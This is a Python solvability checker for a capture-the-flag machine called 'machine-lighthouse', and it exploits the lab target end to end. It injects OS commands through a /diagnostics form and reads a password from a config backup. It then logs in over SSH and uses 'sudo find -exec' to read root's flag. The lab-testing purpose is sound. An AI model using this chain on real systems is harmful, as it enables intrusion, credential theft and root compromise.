#!/usr/bin/env python3
"""Automated solvability check for machine-lighthouse.

Runs inside the attackbox during a checker job. Contract (set by the orchestrator):
  TARGET_HOST     the entry host name (reachable by DNS alias)
  TARGET_PORTS    JSON [{host, port, protocol, label}, ...]
  EXPECTED_FLAGS  JSON {flag_name: value} for every DYNAMIC flag

Exit 0 only when every expected flag was recovered by walking the intended path:
  command injection (www-data) -> leak keeper's password -> SSH as keeper (user flag)
  -> `sudo find` GTFOBins privesc -> root flag.
"""
import html
import json
import os
import re
import subprocess
import sys
import time
import urllib.parse
import urllib.request

HOST = os.environ["TARGET_HOST"]
EXPECTED = json.loads(os.environ.get("EXPECTED_FLAGS", "{}"))
PORTS = json.loads(os.environ.get("TARGET_PORTS", "[]"))
HTTP = next((p["port"] for p in PORTS if p["protocol"] == "http"), 80)
SSH = next((p["port"] for p in PORTS if p["protocol"] == "ssh"), 22)


def log(msg):
    print(f"[solve] {msg}", flush=True)


def inject(cmd):
    """Run `cmd` on the target via the diagnostics command injection, return stdout."""
    payload = f"127.0.0.1; {cmd}"
    data = urllib.parse.urlencode({"host": payload}).encode()
    url = f"http://{HOST}:{HTTP}/diagnostics"
    for _ in range(30):  # the panel may still be starting
        try:
            with urllib.request.urlopen(url, data=data, timeout=10) as r:
                body = r.read().decode(errors="replace")
            m = re.search(r"<pre>(.*?)</pre>", body, re.S)
            # The panel HTML-escapes command output; undo it so leaked values match verbatim.
            return html.unescape(m.group(1) if m else body)
        except Exception as e:  # noqa: BLE001
            log(f"waiting for panel: {e}")
            time.sleep(2)
    raise SystemExit("panel never responded")


def ssh(password, command):
    """Run `command` as keeper over SSH using the leaked password (sshpass is in the box)."""
    return subprocess.run(
        [
            "sshpass", "-p", password, "ssh",
            "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
            "-o", "ConnectTimeout=10", "-p", str(SSH), f"keeper@{HOST}", command,
        ],
        capture_output=True, text=True, timeout=40,
    ).stdout


def main():
    found = {}

    log("foothold: OS command injection on /diagnostics")
    whoami = inject("id -un").strip()
    log(f"running as: {whoami!r}")

    leak = inject("cat /var/www/app/config.py.bak")
    m = re.search(r'MAINTENANCE_PASSWORD\s*=\s*"([^"]+)"', leak)
    if not m:
        log("could not leak keeper password")
        return 1
    password = m.group(1)
    log("leaked keeper's password from the config backup")

    found["user"] = ssh(password, "cat /home/keeper/user.txt").strip()
    log(f"user flag via SSH as keeper: {found['user']!r}")

    # GTFOBins: `sudo find <file> -exec cat {} \;` runs cat as root. The `\;` must survive the
    # remote login shell, so it is backslash-escaped here.
    found["root"] = ssh(password, "sudo /usr/bin/find /root/root.txt -exec cat {} \\;").strip()
    log(f"root flag via sudo find: {found['root']!r}")

    ok = bool(EXPECTED)
    for name, want in EXPECTED.items():
        got = found.get(name)
        if got != want:
            ok = False
        log(f"flag {name}: {'OK' if got == want else 'MISMATCH'}")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
